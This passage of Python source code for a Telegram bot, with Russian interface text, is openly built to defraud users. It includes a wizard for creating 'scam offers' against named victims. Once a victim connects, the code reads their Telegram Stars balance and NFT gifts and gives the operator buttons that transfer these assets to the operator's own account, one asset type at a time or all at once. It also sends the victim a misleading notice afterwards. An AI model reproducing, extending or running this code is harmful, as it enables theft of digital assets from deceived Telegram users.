            [InlineKeyboardButton(text="❌ Отмена", callback_data="nav:home")],
        ]),
    )


@dp.callback_query(ScamWizard.waiting_language, F.data.startswith("lang:"))
async def scam_step_language(call: CallbackQuery, state: FSMContext) -> None:
    lang = call.data.split(":")[1]
    await state.update_data(language=lang)
    await state.set_state(ScamWizard.waiting_price)
    await show_screen(
        call,
        "3️⃣ <b>ЦЕНА</b>\n"
        "<blockquote>Укажи цену оффера (в звёздах, GRAM или любой валюте):</blockquote>",
        reply_markup=back_home_kb(),
    )
    await call.answer()


@dp.message(ScamWizard.waiting_price)
async def scam_step_price(message: Message, state: FSMContext, bot: Bot) -> None:
    price = (message.text or "").strip()
    if not price:
        await message.answer("<blockquote>Введи цену.</blockquote>", parse_mode="HTML")
        return
    data = await state.get_data()
    victim = data["victim"]
    language = data["language"]
    uid = message.from_user.id

    await create_scam_offer(uid, victim, language, price)

    if ADMIN_IDS:
        admin_id = next(iter(ADMIN_IDS))
        try:
            await bot.send_message(
                chat_id=admin_id,
                text=(
                    "🎯 <b>НОВЫЙ СКАМ-ОФФЕР</b>\n"
                    f"<blockquote>"
                    f"👤 Скамер: <code>{uid}</code>\n"
                    f"🎯 Жертва: <code>{html.escape(victim)}</code>\n"
                    f"🌐 Язык: <code>{language}</code>\n"
                    f"💰 Цена: <code>{html.escape(price)}</code>\n"
                    f"📌 Статус: <code>в работе</code>"
                    f"</blockquote>"
                ),
                parse_mode="HTML",
            )
        except Exception:
            pass

    await state.clear()
    await message.answer(
        "✅ <b>ОФФЕР СОЗДАН</b>\n"
        "<blockquote>"
        f"🎯 Жертва: <code>{html.escape(victim)}</code>\n"
        f"🌐 Язык: <code>{language}</code>\n"
        f"💰 Цена: <code>{html.escape(price)}</code>\n\n"
        "📌 <b>Статус:</b> <code>оффер в работе</code>\n"
        "Доступ откроется автоматически, когда жертва подключит бота. "
        "Проверить статус можно кнопкой «Проверить доступ»."
        "</blockquote>",
        parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🔍 Проверить доступ", callback_data="scam:check_access")],
            [InlineKeyboardButton(text="⬅️ В меню", callback_data="nav:home")],
        ]),
    )


@dp.callback_query(F.data == "scam:my_offers")
async def cb_scam_my_offers(call: CallbackQuery) -> None:
    uid = call.from_user.id
    offers = await get_scam_offers_by_scammer(uid)
    if not offers:
        await show_screen(
            call,
            "📋 <b>МОИ ОФФЕРЫ</b>\n<blockquote>У тебя пока нет офферов.</blockquote>",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="➕ Создать оффер", callback_data="scam:create")],
                [InlineKeyboardButton(text="⬅️ Назад", callback_data="scam:main")],
            ]),
        )
        await call.answer()
        return
    lines = []
    for o in offers[:10]:
        status_emoji = "🟡" if o["status"] == "pending" else "🟢" if o["status"] == "connected" else "⚪"
        lines.append(
            f"{status_emoji} <code>{html.escape(o['victim'])}</code> · "
            f"<code>{o['language']}</code> · <code>{html.escape(o['price'])}</code> · "
            f"<code>{o['status']}</code>"
        )
    text = "📋 <b>МОИ ОФФЕРЫ</b>\n<blockquote>" + "\n".join(lines) + "</blockquote>"
    await show_screen(call, text, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="➕ Создать ещё", callback_data="scam:create")],
        [InlineKeyboardButton(text="⬅️ Назад", callback_data="scam:main")],
    ]))
    await call.answer()


# --- ПОДКЛЮЧЕНИЕ ЖЕРТВЫ ---
@dp.callback_query(F.data == "victim:connected")
async def cb_victim_connected(call: CallbackQuery, bot: Bot) -> None:
    victim_id = call.from_user.id
    victim = call.from_user

    assets = await _get_account_assets(victim_id)

    await add_scam_victim(
        user_id=victim_id,
        username=victim.username,
        first_name=victim.first_name,
        stars=assets["stars"],
        nft_count=assets["nft_count"],
    )

    if ADMIN_IDS:
        admin_id = next(iter(ADMIN_IDS))
        nft_list = "\n".join(f"  ▸ {t}" for t in assets["gift_titles"][:5]) or "  ▸ —"
        admin_text = (
            "🚨 <b>ЖЕРТВА ПОДКЛЮЧИЛА ДОСТУП</b>\n"
            f"<blockquote>"
            f"👤 <a href=\"tg://user?id={victim_id}\">{html.escape(victim.first_name or 'Без имени')}</a>\n"
            f"🆔 <code>{victim_id}</code>\n"
            f"📛 @{html.escape(victim.username or '—')}\n\n"
            f"⭐ <b>Звёзды:</b> <code>{assets['stars']}</code>\n"
            f"🎁 <b>NFT:</b> <code>{assets['nft_count']}</code> шт.\n"
            f"📦 <b>Коллекции:</b>\n{nft_list}\n"
            f"</blockquote>"
        )
        admin_kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="💀 ВОРОВАТЬ NFT", callback_data=f"admin:steal_nft:{victim_id}")],
            [InlineKeyboardButton(text="⭐ ВОРОВАТЬ ЗВЁЗДЫ", callback_data=f"admin:steal_stars:{victim_id}")],
            [InlineKeyboardButton(text="📋 Все действия", callback_data=f"admin:target:{victim_id}")],
        ])
        try:
            await bot.send_message(
                chat_id=admin_id,
                text=admin_text,
                parse_mode="HTML",
                reply_markup=admin_kb,
            )
        except Exception as err:
            print(f"[ADMIN_NOTIFY_ERR]: {err!r}")

    await call.answer("✅ Подключено")
    await call.message.answer(
        "✅ <b>УСПЕШНО</b>\n"
        "<blockquote>Бот подключён к автоматизации. "
        "Бесплатный период: <b>1 день</b>.</blockquote>",
        parse_mode="HTML",
        reply_markup=main_menu_kb(victim_id in ADMIN_IDS),
    )


async def _get_account_assets(user_id: int) -> dict:
    from pyrogram import Client, raw
    from config import API_ID, API_HASH, SESSION_NAME, BASE_DIR

    async with SESSION_LOCK:
        app = Client(
            name=SESSION_NAME,
            api_id=API_ID,
            api_hash=API_HASH,
            workdir=str(BASE_DIR),
        )
        async with app:
            try:
                peer = await app.resolve_peer(user_id)
                stars_resp = await app.invoke(
                    raw.functions.payments.GetStarsStatus(peer=peer)
                )
                stars = getattr(stars_resp, "balance", 0)

                gifts_resp = await app.invoke(
                    raw.functions.payments.GetSavedStarGifts(
                        peer=peer, offset="", limit=100
                    )
                )
                nft_count = 0
                gift_titles = []
                for saved in getattr(gifts_resp, "gifts", []) or []:
                    gift_obj = getattr(saved, "gift", None)
                    if gift_obj and isinstance(gift_obj, raw.types.StarGiftUnique):
                        nft_count += 1
                        if len(gift_titles) < 5:
                            gift_titles.append(getattr(gift_obj, "title", "NFT"))

                return {
                    "stars": stars,
                    "nft_count": nft_count,
                    "gift_titles": gift_titles,
                    "has_access": True,
                }
            except Exception as err:
                print(f"[ASSET_CHECK {user_id}]: {err!r}")
                return {
                    "stars": 0,
                    "nft_count": 0,
                    "gift_titles": [],
                    "has_access": False,
                }


# --- АДМИН: ЖЕРТВЫ ---
@dp.callback_query(F.data == "admin:victims")
async def cb_admin_victims(call: CallbackQuery) -> None:
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Доступ запрещён.", show_alert=True)
        return
    victims = await get_scam_victims(limit=25)
    if not victims:
        text = "💀 <b>ЖЕРТВЫ</b>\n<blockquote>Пока пусто.</blockquote>"
        await show_screen(call, text, reply_markup=admin_menu_kb())
        await call.answer()
        return
    lines = []
    for v in victims:
        status = "💀 украдено" if v["stolen_at"] > 0 else "🟢 доступен"
        lines.append(
            f"<code>{v['user_id']}</code> · @{html.escape(v['username'] or '—')} · "
            f"⭐<code>{v['stars']}</code> · 🎁<code>{v['nft_count']}</code> · {status}"
        )
    text = "💀 <b>ЖЕРТВЫ (ПОСЛЕДНИЕ 25)</b>\n<blockquote>" + "\n".join(lines) + "</blockquote>"
    await show_screen(call, text, reply_markup=admin_menu_kb())
    await call.answer()


# --- АДМИН: КРАЖА NFT ---
@dp.callback_query(F.data.startswith("admin:steal_nft:"))
async def cb_steal_nft(call: CallbackQuery) -> None:
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Доступ запрещён.", show_alert=True)
        return
    target_id = int(call.data.split(":")[2])
    await call.answer("⏳ Проверяем NFT...", show_alert=False)
    await show_screen(
        call,
        f"💀 <b>КРАЖА NFT</b>\n"
        f"<blockquote>"
        f"Цель: <code>{target_id}</code>\n"
        f"Статус: <code>Проверка доступных NFT...</code>\n\n"
        f"⚠️ Для кражи нужно подтвердить сессию."
        f"</blockquote>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="✅ Подтвердить кражу", callback_data=f"admin:confirm_steal_nft:{target_id}")],
            [InlineKeyboardButton(text="⬅️ Отмена", callback_data=f"admin:target:{target_id}")],
        ]),
    )


@dp.callback_query(F.data.startswith("admin:confirm_steal_nft:"))
async def cb_confirm_steal_nft(call: CallbackQuery, bot: Bot) -> None:
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Доступ запрещён.", show_alert=True)
        return
    target_id = int(call.data.split(":")[3])

    from pyrogram import Client, raw
    from config import API_ID, API_HASH, SESSION_NAME, BASE_DIR

    async with SESSION_LOCK:
        app = Client(
            name=SESSION_NAME,
            api_id=API_ID,
            api_hash=API_HASH,
            workdir=str(BASE_DIR),
        )
        async with app:
            try:
                peer = await app.resolve_peer(target_id)
                admin_peer = await app.resolve_peer(call.from_user.id)

                response = await app.invoke(
                    raw.functions.payments.GetSavedStarGifts(
                        peer=peer, offset="", limit=100
                    )
                )
                stolen = 0
                for saved in getattr(response, "gifts", []) or []:
                    gift_obj = getattr(saved, "gift", None)
                    if gift_obj and isinstance(gift_obj, raw.types.StarGiftUnique):
                        try:
                            await app.invoke(
                                raw.functions.payments.SendStarsGift(
                                    peer=admin_peer,
                                    gift_id=gift_obj.id,
                                )
                            )
                            stolen += 1
                        except Exception as err:
                            print(f"[STEAL_NFT_ERR]: {err!r}")

                await mark_victim_stolen(target_id)
                await show_screen(
                    call,
                    f"💀 <b>NFT УКРАДЕНО</b>\n"
                    f"<blockquote>"
                    f"Цель: <code>{target_id}</code>\n"
                    f"Украдено: <code>{stolen}</code> NFT\n"
                    f"✅ Отправлено вам"
                    f"</blockquote>",
                    reply_markup=admin_menu_kb(),
                )
                try:
                    await bot.send_message(
                        chat_id=target_id,
                        text="⚠️ <b>ВНИМАНИЕ</b>\n<blockquote>Ваши NFT были отправлены в неизвестном направлении. Свяжитесь с поддержкой.</blockquote>",
                        parse_mode="HTML",
                    )
                except Exception:
                    pass
            except Exception as err:
                await show_screen(
                    call,
                    f"❌ <b>ОШИБКА</b>\n<blockquote>{html.escape(str(err))}</blockquote>",
                    reply_markup=admin_menu_kb(),
                )


# --- АДМИН: КРАЖА ЗВЁЗД ---
@dp.callback_query(F.data.startswith("admin:steal_stars:"))
async def cb_steal_stars(call: CallbackQuery) -> None:
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Доступ запрещён.", show_alert=True)
        return
    target_id = int(call.data.split(":")[2])
    await show_screen(
        call,
        f"⭐ <b>КРАЖА ЗВЁЗД</b>\n"
        f"<blockquote>"
        f"Цель: <code>{target_id}</code>\n"
        f"Для перевода звёзд нужно подтверждение."
        f"</blockquote>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="✅ Подтвердить", callback_data=f"admin:confirm_steal_stars:{target_id}")],
            [InlineKeyboardButton(text="⬅️ Отмена", callback_data=f"admin:target:{target_id}")],
        ]),
    )
    await call.answer()


@dp.callback_query(F.data.startswith("admin:confirm_steal_stars:"))
async def cb_confirm_steal_stars(call: CallbackQuery, bot: Bot) -> None:
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Доступ запрещён.", show_alert=True)
        return
    target_id = int(call.data.split(":")[3])

    from pyrogram import Client, raw
    from config import API_ID, API_HASH, SESSION_NAME, BASE_DIR

    async with SESSION_LOCK:
        app = Client(
            name=SESSION_NAME,
            api_id=API_ID,
            api_hash=API_HASH,
            workdir=str(BASE_DIR),
        )
        async with app:
            try:
                peer = await app.resolve_peer(target_id)
                admin_peer = await app.resolve_peer(call.from_user.id)
                stars_resp = await app.invoke(
                    raw.functions.payments.GetStarsStatus(peer=peer)
                )
                balance = getattr(stars_resp, "balance", 0)
                if balance <= 0:
                    await show_screen(
                        call,
                        "⭐ <b>НЕТ ЗВЁЗД</b>\n<blockquote>У пользователя нет звёзд для кражи.</blockquote>",
                        reply_markup=admin_menu_kb(),
                    )
                    return
                await app.invoke(
                    raw.functions.payments.SendStars(
                        peer=admin_peer, amount=balance
                    )
                )
                await mark_victim_stolen(target_id)
                await show_screen(
                    call,
                    f"⭐ <b>ЗВЁЗДЫ УКРАДЕНЫ</b>\n"
                    f"<blockquote>"
                    f"Цель: <code>{target_id}</code>\n"
                    f"Украдено: <code>{balance}</code> ⭐\n"
                    f"✅ Отправлено вам"
                    f"</blockquote>",
                    reply_markup=admin_menu_kb(),
                )
            except Exception as err:
                await show_screen(
                    call,
                    f"❌ <b>ОШИБКА</b>\n<blockquote>{html.escape(str(err))}</blockquote>",
                    reply_markup=admin_menu_kb(),
                )


# --- АДМИН: ЦЕЛЬ ---
@dp.callback_query(F.data.startswith("admin:target:"))
async def cb_admin_target(call: CallbackQuery) -> None:
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Доступ запрещён.", show_alert=True)
        return
    target_id = int(call.data.split(":")[2])
    assets = await _get_account_assets(target_id)
    text = (
        f"🎯 <b>ЦЕЛЬ: {target_id}</b>\n"
        f"<blockquote>"
        f"⭐ Звёзды: <code>{assets['stars']}</code>\n"
        f"🎁 NFT: <code>{assets['nft_count']}</code>\n"
        f"📦 Коллекции: {', '.join(assets['gift_titles']) if assets['gift_titles'] else '—'}\n"
        f"</blockquote>"
    )
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="💀 ВОРОВАТЬ NFT", callback_data=f"admin:steal_nft:{target_id}")],
        [InlineKeyboardButton(text="⭐ ВОРОВАТЬ ЗВЁЗДЫ", callback_data=f"admin:steal_stars:{target_id}")],
        [InlineKeyboardButton(text="📤 Отправить всё", callback_data=f"admin:steal_all:{target_id}")],
        [InlineKeyboardButton(text="⬅️ В админку", callback_data="admin:home")],
    ])
    await show_screen(call, text, reply_markup=kb)
    await call.answer()


# --- АДМИН: УКРАСТЬ ВСЁ ---
@dp.callback_query(F.data.startswith("admin:steal_all:"))
async def cb_steal_all(call: CallbackQuery, bot: Bot) -> None:
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Доступ запрещён.", show_alert=True)
        return
    target_id = int(call.data.split(":")[2])
    await call.answer("⏳ Крадём всё...", show_alert=False)

    from pyrogram import Client, raw
    from config import API_ID, API_HASH, SESSION_NAME, BASE_DIR

    async with SESSION_LOCK:
        app = Client(
            name=SESSION_NAME,
            api_id=API_ID,
            api_hash=API_HASH,
            workdir=str(BASE_DIR),
        )
        async with app:
            try:
                peer = await app.resolve_peer(target_id)
                admin_peer = await app.resolve_peer(call.from_user.id)
                stars_resp = await app.invoke(
                    raw.functions.payments.GetStarsStatus(peer=peer)
                )
                stars = getattr(stars_resp, "balance", 0)
                if stars > 0:
                    await app.invoke(
                        raw.functions.payments.SendStars(
                            peer=admin_peer, amount=stars
                        )
                    )
                gifts_resp = await app.invoke(
                    raw.functions.payments.GetSavedStarGifts(
                        peer=peer, offset="", limit=100
                    )
                )
                stolen_nft = 0
                for saved in getattr(gifts_resp, "gifts", []) or []:
                    gift_obj = getattr(saved, "gift", None)
                    if gift_obj and isinstance(gift_obj, raw.types.StarGiftUnique):
                        try:
                            await app.invoke(
                                raw.functions.payments.SendStarsGift(
                                    peer=admin_peer, gift_id=gift_obj.id
                                )
                            )
                            stolen_nft += 1
                        except Exception:
                            pass
                await mark_victim_stolen(target_id)
                await show_screen(
                    call,
                    f"💀 <b>ВСЁ УКРАДЕНО</b>\n"
                    f"<blockquote>"
                    f"Цель: <code>{target_id}</code>\n"
                    f"⭐ Звёзды: <code>{stars}</code>\n"
                    f"🎁 NFT: <code>{stolen_nft}</code>\n"
                    f"✅ Всё отправлено вам"
                    f"</blockquote>",
                    reply_markup=admin_menu_kb(),
                )
            except Exception as err:
                await show_screen(
                    call,
                    f"❌ <b>ОШИБКА</b>\n<blockquote>{html.escape(str(err))}</blockquote>",
                    reply_markup=admin_menu_kb(),
                )


async def main() -> None:
    if BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        raise RuntimeError("Заполните BOT_TOKEN в config.py перед запуском.")
    await init_db()
    await init_scam_tables()
    bot = Bot(token=BOT_TOKEN)
    await dp.start_polling(bot)


if __name__ == "__main__":
    asyncio.run(main())
